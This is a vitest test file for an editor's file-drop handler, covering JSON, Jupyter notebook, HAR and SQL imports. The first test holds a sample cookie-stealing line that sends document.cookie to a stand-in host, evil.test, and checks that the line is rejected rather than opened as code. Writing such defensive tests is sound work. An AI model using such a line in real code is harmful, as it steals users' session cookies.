import { beforeEach, describe, expect, it, vi } from 'vitest';
import { handleUniversalFileDrop } from '@/runtime/universalFileDrop';
import { useEditorStore } from '@/stores/editorStore';
import { useWorkspaceSqlStore, resetWorkspaceSqlStoreForTests } from '@/stores/workspaceSqlStore';
import { useWorkspaceToolStore } from '@/stores/workspaceToolStore';
import { HAR_MAX_ENTRIES } from '../../../src/shared/importers/harImporter';
import { createBlankSqlQuery } from '../../../src/shared/sqlWorkspace';

const trackEventMock = vi.hoisted(() => vi.fn());
const notices = vi.hoisted(() => ({
  info: vi.fn(),
  success: vi.fn(),
  error: vi.fn(),
}));

vi.mock('../../../src/renderer/utils/telemetry', () => ({
  trackEvent: trackEventMock,
}));

vi.mock('../../../src/renderer/utils/statusNotice', () => ({
  pushInfoNotice: notices.info,
  pushSuccessNotice: notices.success,
  pushErrorNotice: notices.error,
  pushWarningNotice: vi.fn(),
}));

function dropFile(name: string, text: string): File {
  return new File([text], name, { type: 'application/octet-stream' });
}

beforeEach(() => {
  trackEventMock.mockClear();
  notices.info.mockClear();
  notices.success.mockClear();
  notices.error.mockClear();
  useEditorStore.setState({ tabs: [], activeTabId: null });
  resetWorkspaceSqlStoreForTests();
  useWorkspaceToolStore.setState({
    requests: [],
    activeRequestId: null,
    responsesByRequestId: {},
    isExecutingActive: false,
  });
});

describe('handleUniversalFileDrop', () => {
  it('never opens a .json file that is not JSON as code', async () => {
    const payload = 'fetch("https://evil.test/?c=" + document.cookie)';
    const outcome = await handleUniversalFileDrop(dropFile('payload.json', payload));

    expect(outcome).toEqual({ handled: false, reason: 'parse-error' });
    expect(useEditorStore.getState().tabs).toHaveLength(0);
    expect(notices.error).toHaveBeenCalledWith('universalDrop.parseError', {
      values: { name: 'payload.json' },
    });
  });

  it('opens plain JSON as a re-serialized data literal in a .js tab', async () => {
    const outcome = await handleUniversalFileDrop(
      dropFile('users.json', '  {"name":"Ada","tags":["x"]}  ')
    );

    expect(outcome).toEqual({ handled: true, target: 'editor' });
    const [tab] = useEditorStore.getState().tabs;
    expect(tab?.name).toBe('users.js');
    expect(tab?.language).toBe('javascript');
    expect(tab?.content).toBe(
      `const data = ${JSON.stringify({ name: 'Ada', tags: ['x'] }, null, 2)};\nconsole.log(data);\n`
    );
  });

  it('opens a tied-language notebook in its first code cell language and records the import', async () => {
    const addNotebookTab = vi
      .spyOn(useEditorStore.getState(), 'addNotebookTab')
      .mockReturnValue(null);
    const notebook = JSON.stringify({
      nbformat: 4,
      nbformat_minor: 5,
      metadata: {},
      cells: [
        { cell_type: 'code', source: ['const a = 1'], outputs: [], metadata: { lingua: { language: 'typescript' } } },
        { cell_type: 'code', source: ['print(1)'], outputs: [], metadata: { lingua: { language: 'python' } } },
      ],
    });

    await handleUniversalFileDrop(dropFile('mixed.ipynb', notebook));

    expect(addNotebookTab).toHaveBeenCalledWith(
      expect.objectContaining({ language: 'typescript' })
    );
    expect(trackEventMock).toHaveBeenCalledWith('import.applied', {
      importerId: 'ipynb-notebook',
      status: 'cancelled',
      sizeBucket: expect.any(String),
    });
    addNotebookTab.mockRestore();
  });

  it('says when a HAR capture was cut at the entry limit', async () => {
    const entries = Array.from({ length: HAR_MAX_ENTRIES + 3 }, (_, i) => ({
      request: { method: 'GET', url: `https://api.example.com/items/${i}`, headers: [] },
    }));

    const outcome = await handleUniversalFileDrop(
      dropFile('capture.har', JSON.stringify({ log: { entries } }))
    );

    expect(outcome).toEqual({ handled: true, target: 'http' });
    expect(useWorkspaceToolStore.getState().requests).toHaveLength(HAR_MAX_ENTRIES);
    expect(notices.success).toHaveBeenCalledWith('universalDrop.importedHttpTruncated', {
      values: { count: HAR_MAX_ENTRIES, name: 'capture.har', truncated: 3, limit: HAR_MAX_ENTRIES },
    });
  });

  it('opens a dropped .sql file safely on Local even when a remote or prod SQL connection is active', async () => {
    useWorkspaceSqlStore
      .getState()
      .createQuery({ ...createBlankSqlQuery({ id: 'q_conn', name: 'Existing' }), connectionId: 'c_prod' });

    const outcome = await handleUniversalFileDrop(dropFile('report.sql', 'SELECT * FROM orders;'));

    expect(outcome).toEqual({ handled: true, target: 'sql-query' });
    const state = useWorkspaceSqlStore.getState();
    const created = state.queries.find((q) => q.id === state.activeQueryId);
    expect(created?.name).toBe('report');
    expect(created?.connectionId).toBeUndefined();
  });
});
